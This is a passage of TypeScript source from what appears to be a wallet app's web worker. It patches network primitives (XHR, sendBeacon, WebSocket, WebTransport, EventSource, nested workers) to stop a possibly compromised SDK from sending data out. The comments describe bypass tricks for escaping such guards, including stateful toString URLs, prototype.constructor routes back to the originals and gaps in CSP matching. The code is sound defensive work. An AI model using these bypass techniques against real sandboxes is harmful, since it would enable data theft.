  const cacheProto = (self as unknown as { Cache?: { prototype: Record<string, unknown> } }).Cache?.prototype;
  if (cacheProto !== undefined) {
    cacheProto.add = function () {
      console.error("[wallet.worker] blocked unexpected caches.add");
      return Promise.reject(new Error("Cache.add is not used by this app"));
    };
    cacheProto.addAll = function () {
      console.error("[wallet.worker] blocked unexpected caches.addAll");
      return Promise.reject(new Error("Cache.addAll is not used by this app"));
    };
  }

  // fetch() is the only network primitive @secondts/bark's own README shows
  // it using, but these are patched too on the same "assume a compromised
  // release, not a documented API surface" basis as the fetch patch above —
  // cheap to close now rather than leave as a known bypass.
  // Coerce the URL to a string exactly once and reuse that string for both
  // the check and the real call — same reasoning as the fetch patch above
  // (new Request(input).url, not a re-stringified `input`). An object with
  // a stateful toString() (e.g. one that returns an allowed host the first
  // time and an attacker's host the second) would otherwise pass the check
  // against one value and dispatch against another.
  const realXhrOpen = XMLHttpRequest.prototype.open;
  XMLHttpRequest.prototype.open = function (this: XMLHttpRequest, method: string, url: string | URL, ...rest: unknown[]) {
    // The method too, now that it decides same-origin requests.
    const methodString = String(method);
    const urlString = String(url);
    if (!isAllowedRequest(urlString, methodString)) {
      console.error(`[wallet.worker] blocked unexpected XHR ${methodString} to ${urlString}`);
      throw new Error("Blocked unexpected network request");
    }
    return (realXhrOpen as (...a: unknown[]) => void).apply(this, [methodString, urlString, ...rest]);
  } as typeof XMLHttpRequest.prototype.open;

  if (typeof self.navigator?.sendBeacon === "function") {
    // Patch the prototype, not the instance — WorkerNavigator.prototype
    // .sendBeacon.call(navigator, ...) would otherwise reach the original.
    const proto = Object.getPrototypeOf(self.navigator) as { sendBeacon: typeof navigator.sendBeacon };
    const realSendBeacon = proto.sendBeacon;
    proto.sendBeacon = function (this: Navigator, url: string | URL, data?: BodyInit | null) {
      const urlString = String(url);
      // A beacon is always a POST, so never allowed same-origin.
      if (!isAllowedRequest(urlString, "POST")) {
        console.error(`[wallet.worker] blocked unexpected sendBeacon to ${urlString}`);
        return false;
      }
      return realSendBeacon.call(this, urlString, data);
    };
  }

  // Nothing @secondts/bark documents or this app uses needs EventSource —
  // block it outright rather than allowlisting.
  if ("EventSource" in self) {
    (self as unknown as { EventSource: unknown }).EventSource = function () {
      throw new Error("EventSource is not used by this app");
    };
  }

  // Nothing @secondts/bark documents needs a WebSocket, and this app never
  // opens one itself — block it outright (unlike the main-thread guard,
  // there's no dev-mode HMR client running inside this worker that would
  // need a same-origin exception).
  const RealWebSocket = self.WebSocket;
  const blockedWebSocket = new Proxy(RealWebSocket, {
    construct(_target, args) {
      const url = String(args[0]);
      console.error(`[wallet.worker] blocked unexpected WebSocket to ${url}`);
      throw new Error("WebSocket is not used by this app");
    },
  });
  defineOnGlobalAndPrototype("WebSocket", blockedWebSocket);
  // A Proxy forwards `.prototype` straight to its target, so the untouched
  // original constructor is still reachable as
  // `WebSocket.prototype.constructor` — the exact hole
  // public/fetch-guard.js:106 already closes on the main thread. Per CSP3
  // scheme matching an `https:` source expression also covers `wss:`, so
  // connect-src doesn't stop it either.
  Object.defineProperty(RealWebSocket.prototype, "constructor", {
    value: blockedWebSocket,
    writable: true,
    configurable: true,
  });

  // WebTransport is a network primitive in its own right, exactly like the
  // WebSocket above — it never goes through fetch, and CSP is no backstop
  // either (connect-src is deliberately `https:`, which covers WebTransport's
  // https:// URLs). Nothing @secondts/bark documents needs it. Same treatment
  // as WebSocket: replace it on the global *and* the prototype chain, then
  // close the `.prototype.constructor` route back to the original.
  // typeof === "function", not just `in self`: everything below assumes a
  // real constructor with a .prototype, and this whole function running to
  // completion is load-bearing — a throw here takes the entire wallet worker
  // down with it, not just this one patch.
  if (typeof (self as unknown as { WebTransport?: unknown }).WebTransport === "function") {
    const RealWebTransport = (self as unknown as { WebTransport: new (...a: unknown[]) => unknown }).WebTransport;
    const blockedWebTransport = new Proxy(RealWebTransport, {
      construct(_target, args) {
        console.error(`[wallet.worker] blocked unexpected WebTransport to ${String(args[0])}`);
        throw new Error("WebTransport is not used by this app");
      },
    });
    defineOnGlobalAndPrototype("WebTransport", blockedWebTransport);
    Object.defineProperty(RealWebTransport.prototype, "constructor", {
      value: blockedWebTransport,
      writable: true,
      configurable: true,
    });
  }

  // A compromised SDK release could try to dodge this whole guard by
  // spawning a fresh, unpatched realm. Nothing this app does needs a nested
  // worker from inside the wallet worker.
  if ("Worker" in self) {
    (self as unknown as { Worker: unknown }).Worker = function () {
      throw new Error("Nested Worker is not used by this app");
    };
  }
  if ("SharedWorker" in self) {
    (self as unknown as { SharedWorker: unknown }).SharedWorker = function () {
      throw new Error("SharedWorker is not used by this app");
    };
  }
}
